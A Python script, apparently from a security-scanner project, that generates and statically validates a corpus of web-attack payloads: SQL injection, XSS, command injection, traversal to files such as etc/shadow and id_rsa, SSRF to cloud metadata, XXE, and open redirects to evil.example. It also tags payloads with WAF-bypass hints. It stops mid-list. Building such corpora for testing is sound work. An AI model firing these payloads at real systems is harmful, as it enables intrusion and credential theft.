#!/usr/bin/env python
"""生成 payload 语料库（P4-02）并给出离线静态校验结论（P4-05）。

为什么是生成器而不是手写 1500 条：

- 语料的价值在「攻击类 x sink x 引号 x 回显 x WAF x 变形」这张矩阵，不在某一条字符串；
- 手写 1500 条必然互相抄，回流层（S5-06）按 target_fp 去重后就压成几十条；
- 生成 + 固定种子 = 可复现，测试能重跑比对（同 seed 逐条相同）。

用法（仓库根目录）::

    python scripts/gen_payload_corpus.py                        # 写默认语料文件
    python scripts/gen_payload_corpus.py --count 300 --seed 7 --out tmp/c.json
    python scripts/gen_payload_corpus.py --check-only           # 只统计不落盘

state 语义（P4-05 数 verified>=300 / negative>=100）：

- ``verified``  该条通过了本文件的离线静态校验（真算法，见 ``_VALIDATORS``）；
- ``negative``  被离线静态校验判为不可用，``negative_reason`` 写明撞了哪条规则；
- ``seeded``    chunked / hpp 这类变形作用在传输层，静态校验看不到，不改写 state。

校验器只做**离线静态**判断（引号/注释闭合、标签与事件处理器、分隔符与命令 token、
路径穿越段、URL 可解析且指向内网、扩展名与 content-type 组合、模板表达式括号、
XML 良构性、序列化头合法），不联网、不打靶。
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import ipaddress
import json
import pathlib
import random
import re
import sys
import xml.parsers.expat as expat
from urllib.parse import unquote, urlparse

ROOT = pathlib.Path(__file__).resolve().parents[1]
DEFAULT_OUT = ROOT / "data" / "payload-corpus" / "corpus-20261214.json"
DEFAULT_COUNT = 1500
DEFAULT_SEED = 20261214
SOURCE = "generated:matrix-v1"

VULN_CLASSES = (
    "sqli", "xss", "cmdi", "lfi", "ssrf",
    "upload", "ssti", "xxe", "deserialization", "open_redirect",
)
SINK_OF = {
    "sqli": "sql", "xss": "html", "cmdi": "exec", "lfi": "path", "ssrf": "url",
    "upload": "file", "ssti": "template", "xxe": "xml",
    "deserialization": "deserialize", "open_redirect": "redirect",
}
BYPASS_HINTS = ("comment", "case", "encoding", "chunked", "hpp", "whitespace", "unicode")
STATIC_MUTATIONS = frozenset({"comment", "case", "encoding", "whitespace", "unicode"})
TRANSPORT_MUTATIONS = frozenset({"chunked", "hpp"})
QUOTE_STATES = ("none", "single", "double", "escaped")
WAFS = ("unknown", "modsecurity", "cloudflare", "aws_waf", "f5_asm")
STATES = ("seeded", "verified", "negative", "candidate")
REQUIRED_FIELDS = (
    "id", "class", "sink", "payload", "context", "precondition",
    "target_fp", "state", "verified", "evidence_id", "source",
)
PRECONDITION_KEYS = ("sink", "quote", "error_visible", "waf", "bypass_hint")

PARAMS = ("q", "id", "search", "url", "file", "next", "name", "cmd", "return", "data")


# --------------------------------------------------------------------------
# 编码/转义还原：所有校验都在「攻击者真正发出去的字符」上做判断
# --------------------------------------------------------------------------
_RE_UNICODE_ESC = re.compile(r"\\u([0-9a-fA-F]{4})")
_RE_HEX_ESC = re.compile(r"\\x([0-9a-fA-F]{2})")
_FULLWIDTH = {
    "\uff0e": ".", "\uff0f": "/", "\uff1c": "<", "\uff1e": ">", "\uff1b": ";",
    "\uff1a": ":", "\uff5b": "{", "\uff5d": "}", "\uff3c": "\\", "\uff02": '"',
    "\uff07": "'", "\uff06": "&", "\uff5c": "|", "\u3002": ".",
}


def decode(text: str) -> str:
    """还原 \\uXXXX / %xx（两轮，覆盖双重编码）/ 全角等价字符。

    顺序要紧：先还原 ``\\uXXXX`` 再 unquote，否则 ``\\u0025`` 这种"先转义百分号"的
    变形会把 ``%0a`` 变成解不动的死字符。
    """
    s = text
    for _ in range(2):
        nxt = _RE_UNICODE_ESC.sub(lambda m: chr(int(m.group(1), 16)), s)
        nxt = unquote(nxt)
        if nxt == s:
            break
        s = nxt
    for src, dst in _FULLWIDTH.items():
        s = s.replace(src, dst)
    return s


def unescape_bytes(text: str) -> str:
    """把 ``\\xNN`` 还原成单字节字符（latin-1 语义），用于序列化头解析。"""
    return _RE_HEX_ESC.sub(lambda m: chr(int(m.group(1), 16)), text)


# --------------------------------------------------------------------------
# 十个离线静态校验器：返回 None = 通过，返回字符串 = 不可用原因
# --------------------------------------------------------------------------
_SQL_WORDS = ("OR", "AND", "UNION", "SELECT", "SLEEP", "IF", "EXISTS",
              "CAST", "BETWEEN", "WAITFOR", "LIKE")
_SQL_TERMINATOR = re.compile(r"(--\s*-?|#)\s*$|/\*.*\*/\s*$")
_SQL_ANY_TERMINATOR = re.compile(r"--|#|/\*")


def _v_sqli(dec: str, entry: dict) -> str | None:
    if not dec.strip():
        return "empty_payload"
    if dec.count("(") != dec.count(")"):
        return "paren_unbalanced"
    up = dec.upper()
    if "UNION" in up and "SELECT" not in up:
        return "union_without_select"
    if not any(re.search(rf"\b{w}\b", up) for w in _SQL_WORDS):
        return "keyword_missing"
    if "/*" in dec and "*/" not in dec:
        return "comment_unbalanced"
    singles, doubles = dec.count("'"), dec.count('"')
    terminated = bool(_SQL_TERMINATOR.search(dec))
    if singles % 2 or doubles % 2:
        if not terminated:
            return "quote_unclosed"
    return None


_XSS_PRIMITIVE = re.compile(r"(?is)(<[a-z][^>]*>|on[a-z]+\s*=|javascript:|srcdoc\s*=)")
_XSS_HANDLER = re.compile(r"(?i)\bon[a-z]+\s*=\s*")


def _v_xss(dec: str, entry: dict) -> str | None:
    if not dec.strip():
        return "empty_payload"
    # 只数「自己开出来的标签」：注入点前面那截 `">` / `'` 是在闭合原属性，不是标签
    start = dec.find("<")
    if start >= 0:
        seg = dec[start:]
        opens, closes = seg.count("<"), seg.count(">")
        if opens != closes:
            # 末尾那个标签被页面后面的字节闭合是常态（如 `"><img ... onerror=alert(1)//`），
            # 但前提是它带着完整的事件处理器；否则就是没闭合的壳子。
            if not (closes == opens - 1 and _XSS_HANDLER.search(seg)):
                return "tag_unbalanced"
    if re.search(r"(?is)<script", dec) and not re.search(r"(?is)</script", dec):
        return "script_unclosed"
    if dec.count("(") != dec.count(")"):
        return "js_paren_unbalanced"
    for m in _XSS_HANDLER.finditer(dec):
        rest = dec[m.end():]
        if rest[:1] in ("'", '"'):
            rest = rest[1:]
        val = re.split(r"[\s>]", rest, 1)[0] if rest else ""
        if not val:
            return "handler_empty"
    if not _XSS_PRIMITIVE.search(dec):
        return "primitive_missing"
    return None


_CMDI_SEP = re.compile(r"(;|\|\||\||&&|&|\$\(|`|\n|\r)")
_CMD_WORDS = frozenset({
    "id", "whoami", "uname", "hostname", "pwd", "ls", "cat", "nslookup",
    "ping", "sleep", "curl", "wget", "echo", "env", "printenv", "ifconfig",
    "ipconfig", "dir", "type", "netstat", "ps",
})


def _v_cmdi(dec: str, entry: dict) -> str | None:
    if not dec.strip():
        return "empty_payload"
    if dec.count("(") != dec.count(")"):
        return "paren_unbalanced"
    if dec.count("`") % 2:
        return "backtick_unbalanced"
    if not _CMDI_SEP.search(dec):
        return "separator_missing"
    seg = None
    m = re.search(r"\$\((.*?)\)", dec)
    if m:
        seg = m.group(1)
    if seg is None:
        m = re.search(r"`(.*?)`", dec)
        if m:
            seg = m.group(1)
    if seg is None:
        seg = re.split(r";|\|\||\||&&|&|\n|\r", dec)[-1]
    seg = re.sub(r"#.*$", "", seg).split(">")[0].strip().strip("\"'")
    words = seg.split()
    if not words:
        return "command_missing"
    if words[0].lower() not in _CMD_WORDS:
        return "command_token_unknown"
    return None


_LFI_TRAV = re.compile(r"(?<!\.)\.\./|(?<!\.)\.\.\\")
_LFI_TARGET_OK = re.compile(
    r"\.|passwd|shadow|group|hostname|hosts|environ|id_rsa|id_ed25519|authorized_keys|"
    r"known_hosts|win\.ini|system\.ini|boot\.ini|config|web\.config|bash_history|"
    r"access\.log|error\.log|\.env|netrc|motd|crontab|fstab|resolv\.conf|settings",
    re.I,
)


def _v_lfi(dec: str, entry: dict) -> str | None:
    if not dec.strip():
        return "empty_payload"
    s = dec.replace("....//", "../").replace("....\\\\", "..\\")
    if not _LFI_TRAV.search(s):
        return "traversal_missing"
    target = re.split(r"[/\\]", s)[-1]
    if "\x00" in target:
        target = target.split("\x00")[0]
    target = target.split("?")[0].split("#")[0].strip()
    if not target:
        return "target_missing"
    if not _LFI_TARGET_OK.search(target):
        return "target_implausible"
    return None


_SENSITIVE_FILE = re.compile(r"(etc/|proc/|windows/|\.php|\.ini|\.yml|\.env|web\.config)", re.I)
_URL_SCHEMES = ("http", "https", "gopher", "dict", "ftp")


def _to_ip(host: str):
    """把 127.0.0.1 / localhost / [::1] / 0x7f.0.0.1 / 2130706433 / 127.1 都还原成 IP。"""
    h = host.strip().strip("[]").strip().lower()
    if not h:
        return None
    try:
        return ipaddress.ip_address(h)
    except ValueError:
        pass
    if h == "localhost":
        return ipaddress.ip_address("127.0.0.1")
    if not re.fullmatch(r"[0-9a-fx.]+", h):
        return None
    parts = h.split(".")
    try:
        vals = []
        for p in parts:
            if p.startswith("0x"):
                vals.append(int(p, 16))
            elif len(p) > 1 and p.startswith("0"):
                vals.append(int(p, 8))
            else:
                vals.append(int(p))
    except ValueError:
        return None
    if any(v < 0 for v in vals):
        return None
    if len(vals) == 1:
        v = vals[0]
        vals = [(v >> 24) & 255, (v >> 16) & 255, (v >> 8) & 255, v & 255]
    elif len(vals) == 2:
        vals = [vals[0], (vals[1] >> 16) & 255, (vals[1] >> 8) & 255, vals[1] & 255]
    elif len(vals) == 3:
        vals = [vals[0], vals[1], (vals[2] >> 8) & 255, vals[2] & 255]
    if len(vals) != 4 or any(v > 255 for v in vals):
        return None
    return ipaddress.ip_address(".".join(str(v) for v in vals))


def _v_ssrf(dec: str, entry: dict) -> str | None:
    if not dec.strip():
        return "empty_payload"
    try:
        u = urlparse(dec.strip())
    except ValueError:
        return "url_unparsable"
    sch = (u.scheme or "").lower()
    if not sch:
        return "scheme_missing"
    if sch == "file":
        if not _SENSITIVE_FILE.search(u.path or ""):
            return "file_target_not_sensitive"
        return None
    if sch not in _URL_SCHEMES:
        return "scheme_unsupported"
    try:
        host = u.hostname
        _ = u.port
    except ValueError:
        return "port_out_of_range"
    if not host:
        return "host_missing"
    ip = _to_ip(host)
    if ip is None:
        return "host_not_internal"
    if not (ip.is_loopback or ip.is_private or ip.is_link_local):
        return "host_not_internal"
    return None


_RISKY_EXT = frozenset({
    "php", "php3", "php4", "php5", "php7", "phtml", "pht", "phar", "jsp",
    "jspx", "jsw", "jsv", "asp", "aspx", "ashx", "asmx", "cer", "war",
    "cgi", "pl", "py", "sh", "exe",
})
_CT_OK = frozenset({
    "image/jpeg", "image/png", "image/gif", "image/webp", "text/plain",
    "application/octet-stream", "multipart/form-data", "application/x-php",
})
_CT_FAMILY = {"image/jpeg": "jpeg", "image/png": "png", "image/gif": "gif", "image/webp": "webp"}


def _v_upload(dec: str, entry: dict) -> str | None:
    name = dec.strip()
    if not name:
        return "empty_payload"
    if any(ch in name for ch in '<>:"|?*'):
        return "filename_reserved_char"
    if ".." in name or "\x00" in name:
        return "filename_traversal"
    if "/" in name or "\\" in name or name.startswith("/"):
        return "filename_path_component"
    # 解析器差异才是上传绕过的本体：``shell.php;.jpg`` 的 ``;`` 后是路径参数，
    # ``shell.php .jpg`` 的空格会被部分实现吃掉，两处都先归一再判断扩展名。
    norm = re.sub(r";[^.]*", "", name)
    norm = re.sub(r"\s+", "", norm)
    parts = [p for p in norm.lower().rstrip(". ").split(".") if p]
    if not parts:
        return "extension_missing"
    last = parts[-1]
    prev = parts[-2] if len(parts) > 1 else ""
    if last not in _RISKY_EXT and prev not in _RISKY_EXT:
        return "extension_not_executable"
    ctx = entry.get("context") or {}
    ct = str(ctx.get("content_type", "")).lower()
    if ct not in _CT_OK:
        return "content_type_rejected"
    magic = str(ctx.get("magic", "none")).lower()
    fam = _CT_FAMILY.get(ct)
    if fam and magic != fam:
        return "magic_mismatch"
    if not fam and magic != "none":
        return "magic_unexpected"
    return None


_SSTI_PROBE = re.compile(
    r"(\d+['\"]?\s*[*+\-/]\s*['\"]?\d+|__class__|__globals__|__mro__|__subclasses__|"
    r"\bconfig\b|\bself\b|\bcycler\b|\blipsum\b|\brequest\b|popen|\bsystem\s*\(|"
    r"\bexec\s*\(|getRuntime|\battr\s*\(|\brange\s*\(|\bint\b|T\s*\()"
)


def _v_ssti(dec: str, entry: dict) -> str | None:
    if not dec.strip():
        return "empty_payload"
    opened = False
    for op, cl in (("{{", "}}"), ("${", "}"), ("<%", "%>"), ("#{", "}")):
        if op in dec:
            opened = True
            if dec.count(op) != dec.count(cl):
                return "delim_unbalanced"
    if "<#" in dec and ">" not in dec[dec.index("<#"):]:
        return "directive_unclosed"
    if not opened:
        return "delimiter_missing"
    if dec.count("(") != dec.count(")") or dec.count("[") != dec.count("]"):
        return "bracket_unbalanced"
    if not _SSTI_PROBE.search(dec):
        return "expression_missing"
    return None


_RE_ENTITY_DECL = re.compile(
    r"<!ENTITY\s+(%?)\s*([A-Za-z_][\w.\-]*)\s+(\"[^\"]*\"|'[^']*'|SYSTEM\s|PUBLIC\s)"
)


def _xml_wellformed(text: str) -> str | None:
    parser = expat.ParserCreate()
    parser.ExternalEntityRefHandler = lambda *a: 1
    try:
        parser.Parse(text, True)
    except expat.ExpatError as exc:
        return f"xml_malformed:{exc}"
    return None


def _v_xxe(dec: str, entry: dict) -> str | None:
    if not dec.strip():
        return "empty_payload"
    if "<!DOCTYPE" not in dec:
        return "doctype_missing"
    if "]>" not in dec:
        return "dtd_unterminated"
    if "<!ENTITY" not in dec:
        return "entity_decl_missing"
    if not re.search(r"\b(SYSTEM|PUBLIC)\b", dec):
        return "entity_not_external"
    body = dec.split("]>", 1)[1]
    if not body.strip():
        return "document_body_missing"
    declared = {m.group(2) for m in _RE_ENTITY_DECL.finditer(dec)}
    refs = set(re.findall(r"&([A-Za-z_][\w.\-]*);", body))
    refs |= set(re.findall(r"%([A-Za-z_][\w.\-]*);", dec))
    if not refs:
        return "entity_reference_missing"
    undef = sorted(refs - declared)
    if undef:
        return "entity_undefined:" + ",".join(undef)[:40]
    err = _xml_wellformed(dec)
    if err:
        return err
    return None


def _php_check(s: str) -> str | None:
    if s.count("{") != s.count("}"):
        return "php_brace_unbalanced"
    if not s.endswith("}"):
        return "php_terminator_missing"
    if s.count('"') % 2:
        return "php_quote_unbalanced"
    m = re.match(r'^O:(\d+):"([^"]*)":(\d+):\{(.*)\}$', s, re.S)
    if m:
        if int(m.group(1)) != len(m.group(2)):
            return "php_classname_length"
        body = m.group(4)
    else:
        m = re.match(r"^a:(\d+):\{(.*)\}$", s, re.S)
        if not m:
            return "php_header_invalid"
        body = m.group(2)
    for sm in re.finditer(r's:(\d+):"((?:[^"\\]|\\.)*)";', body):
        if int(sm.group(1)) != len(sm.group(2)):
            return "php_string_length"
    return None


def _v_deser(dec: str, entry: dict) -> str | None:
    if not dec.strip():
        return "empty_payload"
    raw = unescape_bytes(dec)
    if raw.startswith("\x80\x04") or raw.startswith("\x80\x05"):
        if not raw.endswith("."):
            return "pickle_no_stop"
        if len(raw) < 8:
            return "pickle_truncated"
        return None
    if raw.startswith("\xac\xed\x00\x05"):
        if len(raw) < 24:
            return "java_stream_truncated"
        if raw[4:6] != "sr":
            return "java_marker_missing"
        n = int.from_bytes(raw[6:8].encode("latin-1", "replace"), "big")
        name = raw[8:8 + n]
        if n == 0 or len(name) != n:
            return "java_classname_truncated"
        if not all(0x20 <= ord(ch) < 0x7F for ch in name):
            return "java_classname_not_ascii"
        return None
    if raw.startswith("\x04\x08"):
        if len(raw) < 8:
            return "ruby_marshal_truncated"
        if ":" not in raw:
            return "ruby_symbol_missing"
        return None
    if raw.startswith("rO0AB"):
        try:
            blob = base64.b64decode(raw, validate=True)
        except Exception:  # noqa: BLE001 - 任意解码失败都算不可用
            return "java_b64_invalid"
        if not blob.startswith(b"\xac\xed\x00\x05"):
            return "java_b64_magic"
        return None
    if re.match(r"^[Oa]:\d+:", raw):
        return _php_check(raw)
    return "format_unknown"


_TARGET_HOST = "app.internal"


def _v_open_redirect(dec: str, entry: dict) -> str | None:
    if not dec.strip():
        return "empty_payload"
    s = dec.strip()
    if "^" in s:
        return "placeholder_left"
    if "[" in s and "]" not in s:
        return "url_unparsable"
    try:
        u = urlparse(s)
    except ValueError:
        return "url_unparsable"
    sch = (u.scheme or "").lower()
    if sch and sch not in ("http", "https"):
        return "scheme_not_http"
    try:
        host = u.hostname
        _ = u.port
    except ValueError:
        return "port_out_of_range"
    # `https://evil.example\@app.internal/`：反斜杠结束不了 userinfo，浏览器按
    # 攻击者主机解析，解析器按可信主机解析——这个差异本身就是可用绕过。
    netloc = u.netloc or ""
    if "@" in netloc:
        userinfo = netloc.rsplit("@", 1)[0]
        if "." in userinfo:
            return None
    if host:
        if host == _TARGET_HOST or host.endswith("." + _TARGET_HOST):
            return "redirect_same_host"
        return None
    # 参数里嵌了绝对 URL（`/redirect?url=https://evil/`）也是开放重定向
    m = re.search(r"(?i)https?://([A-Za-z0-9_.\-]+|\[[0-9a-f:]+\])", s)
    if m:
        embedded = m.group(1).strip("[]").lower()
        if embedded != _TARGET_HOST and not embedded.endswith("." + _TARGET_HOST):
            return None
    path = (u.path or "").lstrip("/")
    first = path.split("/")[0]
    if "." in first:
        return None
    return "no_external_target"


_VALIDATORS = {
    "sqli": _v_sqli,
    "xss": _v_xss,
    "cmdi": _v_cmdi,
    "lfi": _v_lfi,
    "ssrf": _v_ssrf,
    "upload": _v_upload,
    "ssti": _v_ssti,
    "xxe": _v_xxe,
    "deserialization": _v_deser,
    "open_redirect": _v_open_redirect,
}


# --------------------------------------------------------------------------
# 已知 WAF 黑名单：命中且无可信绕过方向 = 不可用（P4-05 negative 的真实来源之一）
# --------------------------------------------------------------------------
_WAF_BLACKLIST = {
    "sqli": re.compile(r"(?i)\b(union|select|or|and|sleep|waitfor|between|exists|cast)\b"),
    "xss": re.compile(r"(?i)(<script|on[a-z]+\s*=|javascript:)"),
    "cmdi": re.compile(r"(?i)([;|&`]|\$\(|\n|\r)"),
    "lfi": re.compile(r"(?i)(\.\./|\.\.\\|%2e%2e|etc/passwd|win\.ini)"),
    "ssrf": re.compile(r"(?i)(127\.0\.0\.1|localhost|169\.254\.169\.254|\[::1\]|0x7f|2130706433)"),
    "upload": re.compile(r"(?i)\.(php|php5|phtml|pht|phar|jsp|jspx|asp|aspx|cer)"),
    "ssti": re.compile(r"(\{\{|\$\{|<%|#\{)"),
    "xxe": re.compile(r"(?i)(<!entity|<!doctype)"),
    "deserialization": re.compile(r"(\\x80\\x0[45]|\\xac\\xed|\\x04\\x08|rO0AB|[Oa]:\d+:)"),
    "open_redirect": re.compile(r"(?i)(https?:|^//|\\\\|^/\\)"),
}
_EVASION_HINTS = {
    "sqli": {"comment", "case", "whitespace", "hpp", "chunked"},
    "xss": {"case", "whitespace", "hpp", "chunked"},
    "cmdi": {"comment", "whitespace", "hpp", "chunked"},
    "lfi": {"encoding", "unicode", "hpp", "chunked"},
    "ssrf": {"unicode", "hpp", "chunked"},
    "upload": {"case", "unicode", "hpp", "chunked"},
    "ssti": {"encoding", "unicode", "hpp", "chunked"},
    "xxe": {"encoding", "unicode", "hpp", "chunked"},
    "deserialization": {"encoding", "unicode", "hpp", "chunked"},
    "open_redirect": {"case", "encoding", "unicode", "hpp", "chunked"},
}
# 看起来像绕过方向、但对这类 WAF 规则无效的那一个（negative 分支要用它）
NON_EVASION_HINT = {
    "sqli": "encoding", "xss": "encoding", "cmdi": "encoding", "lfi": "case",
    "ssrf": "encoding", "upload": "encoding", "ssti": "case", "xxe": "case",
    "deserialization": "case", "open_redirect": "whitespace",
}
# 需要补一个「真的能过」的方向时用它
_EVASION_FALLBACK = {
    "sqli": "comment", "xss": "case", "cmdi": "whitespace", "lfi": "unicode",
    "ssrf": "unicode", "upload": "case", "ssti": "unicode", "xxe": "unicode",
    "deserialization": "unicode", "open_redirect": "case",
}


def _waf_blocked(dec: str, entry: dict) -> str | None:
    pre = entry.get("precondition") or {}
    if pre.get("waf", "unknown") == "unknown":
        return None
    rx = _WAF_BLACKLIST.get(entry.get("class", ""))
    if not rx or not rx.search(dec):
        return None
    hints = set(pre.get("bypass_hint") or ())
    if hints & _EVASION_HINTS.get(entry.get("class", ""), set()):
        return None
    return "waf_blacklist_hit: 已知 WAF 规则命中且无有效绕过方向"


def validate_entry(entry: dict) -> tuple[bool, str]:
    """离线静态校验一条语料。返回 (是否可用, 原因)。结构非法直接抛 ValueError。"""
    validate_schema(entry)
    dec = decode(entry["payload"])
    reason = _VALIDATORS[entry["class"]](dec, entry)
    if reason:
        return False, reason
    waf = _waf_blocked(dec, entry)
    if waf:
        return False, waf
    return True, ""


# --------------------------------------------------------------------------
# schema 校验（测试里当反例断言用）
# --------------------------------------------------------------------------
def validate_schema(entry: dict) -> None:
    if not isinstance(entry, dict):
        raise ValueError("entry: not a dict")
    missing = [k for k in REQUIRED_FIELDS if k not in entry]
    if missing:
        raise ValueError(f"entry: missing fields {missing}")
    cls = entry["class"]
    if cls not in VULN_CLASSES:
        raise ValueError(f"entry: illegal class {cls!r}")
    if entry["sink"] != SINK_OF[cls]:
        raise ValueError(f"entry: sink {entry['sink']!r} != {SINK_OF[cls]!r} for {cls}")
    if not isinstance(entry["context"], dict):
        raise ValueError("entry: context is not a dict")
    if not isinstance(entry["payload"], str) or not entry["payload"]:
        raise ValueError("entry: payload must be a non-empty string")
    pre = entry["precondition"]
    if not isinstance(pre, dict):
        raise ValueError("entry: precondition is not a dict")
    lack = [k for k in PRECONDITION_KEYS if k not in pre]
    if lack:
        raise ValueError(f"entry: precondition missing dims {lack}")
    if pre["sink"] != SINK_OF[cls]:
        raise ValueError("entry: precondition.sink mismatches class sink")
    if pre["quote"] not in QUOTE_STATES:
        raise ValueError(f"entry: illegal quote {pre['quote']!r}")
    if not isinstance(pre["error_visible"], bool):
        raise ValueError("entry: error_visible must be bool")
    if pre["waf"] not in WAFS:
        raise ValueError(f"entry: illegal waf {pre['waf']!r}")
    hints = pre["bypass_hint"]
    if not isinstance(hints, list) or not hints:
        raise ValueError("entry: bypass_hint must be a non-empty list")
    bad = [h for h in hints if h not in BYPASS_HINTS]
    if bad:
        raise ValueError(f"entry: illegal bypass_hint {bad}")
    if len(set(hints)) != len(hints):
        raise ValueError("entry: duplicate bypass_hint")
    if not re.fullmatch(r"sha1:[0-9a-f]{40}", str(entry["target_fp"])):
        raise ValueError("entry: target_fp must be sha1:<40 hex>")
    if entry["source"] != SOURCE:
        raise ValueError(f"entry: illegal source {entry['source']!r}")
    state = entry["state"]
    if state not in STATES:
        raise ValueError(f"entry: illegal state {state!r}")
    if not isinstance(entry["id"], str) or not re.fullmatch(r"[a-z_]+-\d{4}", entry["id"]):
        raise ValueError(f"entry: illegal id {entry['id']!r}")
    if state == "verified":
        if entry["verified"] is not True:
            raise ValueError("entry: state=verified but verified is not True")
        if not entry["evidence_id"]:
            raise ValueError("entry: state=verified without evidence_id")
    elif state == "negative":
        if entry["verified"] is not False:
            raise ValueError("entry: state=negative but verified is True")
        if not entry.get("negative_reason"):
            raise ValueError("entry: state=negative without negative_reason")
    else:
        if entry["verified"] is not False:
            raise ValueError(f"entry: state={state} but verified is True")
        if entry["evidence_id"]:
            raise ValueError(f"entry: state={state} must not carry evidence_id")


# --------------------------------------------------------------------------
# 矩阵：攻击类 x 模板 x token（= payload 文本的主体），其余维度按 j 轮转
# --------------------------------------------------------------------------
# 每个类 15 个模板 x 10 个 token = 150 个互不相同的 payload 文本位。
TOKENS = {
    "sqli": ("1", "2", "3", "4", "5", "6", "7", "8", "9", "10"),
    "xss": ("1", "2", "3", "4", "5", "6", "7", "8", "9", "10"),
    "cmdi": ("id", "whoami", "uname", "hostname", "pwd", "ls /", "cat /etc/hostname",
             "nslookup a.example", "ping -c 1 127.0.0.1", "echo pwn"),
    "lfi": ("etc/passwd", "etc/hostname", "proc/self/environ", "windows/win.ini",
            "var/www/html/config.php", "etc/shadow", "root/.ssh/id_rsa",
            "windows/system32/drivers/etc/hosts", "var/log/apache2/access.log",
            "home/user/.bash_history"),
    "ssrf": ("127.0.0.1", "localhost", "169.254.169.254", "[::1]", "0x7f.0.0.1",
             "2130706433", "10.0.0.5", "192.168.1.1", "172.16.0.10", "127.1"),
    "upload": ("php", "php5", "phtml", "pht", "phar", "jsp", "jspx", "asp", "aspx", "cer"),
    "ssti": ("7", "8", "9", "10", "11", "12", "13", "14", "15", "16"),
    "xxe": ("file:///etc/passwd", "file:///etc/hostname", "file:///c:/windows/win.ini",
            "file:///c:/windows/system.ini", "http://127.0.0.1:8080/internal",
            "http://127.0.0.1:6379/", "file:///proc/self/environ",
            "http://169.254.169.254/latest/meta-data/", "file:///var/www/html/config.php",
            "http://127.0.0.1:8500/v1/agent/self"),
    "deserialization": ("1", "2", "3", "4", "5", "6", "7", "8", "9", "10"),
    "open_redirect": ("evil.example", "attacker.example", "evil.example:8080",
                      "198.51.100.7", "evil.example/path", "sub.evil.example",
                      "evil.example?x=1", "xn--p1ai.example", "evil.example#f",
                      "127.0.0.1:9999"),
}

# 模板 = (文本, 语境元数据)；文本里 {t} 会被 token 替换。
_TEMPLATES = {
    "sqli": (
        ("' OR {t}={t}-- -", {"dbms": "mysql"}),
        ('" OR {t}={t}#', {"dbms": "mysql"}),
        ("\\' OR '{t}'='{t}-- -", {"dbms": "mysql"}),
        ("{t} OR {t}={t}", {"dbms": "postgres"}),
        ("1' AND SLEEP({t})-- -", {"dbms": "mysql"}),
        ('1" AND SLEEP({t})#', {"dbms": "mysql"}),
        ("' UNION SELECT {t},NULL,NULL-- -", {"dbms": "mysql"}),
        ("' UNION ALL SELECT NULL,{t},NULL-- -", {"dbms": "postgres"}),
        ("1'; SELECT {t}-- -", {"dbms": "mssql"}),
        ("' AND (SELECT {t} FROM dual)={t}-- -", {"dbms": "oracle"}),
        ("' OR {t}=CAST('{t}' AS INT)-- -", {"dbms": "mssql"}),
        ("1 AND IF({t}={t},SLEEP({t}),0)-- -", {"dbms": "mysql"}),
        ("' OR EXISTS(SELECT {t})-- -", {"dbms": "sqlite"}),
        ("' OR {t} BETWEEN {t} AND {t}-- -", {"dbms": "mysql"}),
        ("1'; WAITFOR DELAY '0:0:{t}'-- -", {"dbms": "mssql"}),
    ),
    "xss": (
        ("<script>alert({t})</script>", {"sink_ctx": "html_text"}),
        ('"><script>alert({t})</script>', {"sink_ctx": "attr_double"}),
        ("<img src=x onerror=alert({t})>", {"sink_ctx": "html_text"}),
        ('"><svg/onload=alert({t})>', {"sink_ctx": "attr_double"}),
        ("\\' onmouseover='alert({t})", {"sink_ctx": "attr_single"}),
        ("javascript:alert({t})", {"sink_ctx": "href"}),
        ("<details open ontoggle=alert({t})>", {"sink_ctx": "html_text"}),
        ('<iframe src="javascript:alert({t})"></iframe>', {"sink_ctx": "html_text"}),
        ("<body onload=alert({t})>", {"sink_ctx": "html_text"}),
        ('<a href="javascript:alert({t})">x</a>', {"sink_ctx": "html_text"}),
        ("<input autofocus onfocus=alert({t})>", {"sink_ctx": "html_text"}),
        ("<math><mtext><script>alert({t})</script>", {"sink_ctx": "mutation_xss"}),
        ("<svg><animate onbegin=alert({t}) />", {"sink_ctx": "html_text"}),
        ('"><img src=x onerror=alert({t})//', {"sink_ctx": "attr_double"}),
        ("<video><source onerror=alert({t})>", {"sink_ctx": "html_text"}),
    ),
    "cmdi": (
        (";{t}", {"shell": "sh", "os": "linux"}),
        ("|{t}", {"shell": "sh", "os": "linux"}),
        ("||{t}", {"shell": "bash", "os": "linux"}),
        ("&&{t}", {"shell": "bash", "os": "linux"}),
        ("&{t}", {"shell": "cmd", "os": "windows"}),
        ("$({t})", {"shell": "bash", "os": "linux"}),
        ("`{t}`", {"shell": "sh", "os": "linux"}),
        ("%0a{t}", {"shell": "sh", "os": "linux"}),
        ("x;{t};{t}", {"shell": "sh", "os": "linux"}),
        ("x|{t}#", {"shell": "sh", "os": "linux"}),
        ('";{t}"', {"shell": "sh", "os": "linux"}),
        ("'||{t}", {"shell": "bash", "os": "linux"}),
        ("1; {t} #", {"shell": "sh", "os": "linux"}),
        ("${{IFS}};{t}", {"shell": "bash", "os": "linux"}),
        (";{t}>/dev/null", {"shell": "sh", "os": "linux"}),
    ),
    "lfi": (
        ("../../../../{t}", {"wrapper": "none", "os": "linux"}),
        ("..%2f..%2f..%2f..%2f{t}", {"wrapper": "none", "os": "linux"}),
        ("%2e%2e%2f%2e%2e%2f{t}", {"wrapper": "none", "os": "linux"}),
        ("....//....//{t}", {"wrapper": "none", "os": "linux"}),
        ("..\\..\\..\\..\\{t}", {"wrapper": "none", "os": "windows"}),
        ("/var/www/../../../../{t}", {"wrapper": "none", "os": "linux"}),
        ("./../../../../{t}", {"wrapper": "none", "os": "linux"}),
        ("..%5c..%5c{t}", {"wrapper": "none", "os": "windows"}),
        ("....\\\\....\\\\{t}", {"wrapper": "none", "os": "windows"}),
        ("../../../../{t}%00.png", {"wrapper": "none", "os": "linux"}),
        ("../../../../{t}?x=1", {"wrapper": "none", "os": "linux"}),
        ("../../../../{t}#x", {"wrapper": "none", "os": "linux"}),
        (".%2e/.%2e/{t}", {"wrapper": "none", "os": "linux"}),
        ("..%252f..%252f{t}", {"wrapper": "none", "os": "linux"}),
        ("....//..%2f{t}", {"wrapper": "none", "os": "linux"}),
    ),
    "ssrf": (
        ("http://{t}:80/", {"egress": "http", "target": "loopback"}),
        ("https://{t}/latest/meta-data/", {"egress": "https", "target": "metadata"}),
        ("gopher://{t}:6379/_PING", {"egress": "gopher", "target": "internal_service"}),
        ("http://{t}:8080/actuator/env", {"egress": "http", "target": "internal_service"}),
        ("http://user:pass@{t}/", {"egress": "http", "target": "loopback"}),
        ("http://{t}:22/", {"egress": "http", "target": "internal_service"}),
        ("http://{t}//admin", {"egress": "http", "target": "internal_service"}),
        ("dict://{t}:11211/stat", {"egress": "dict", "target": "internal_service"}),
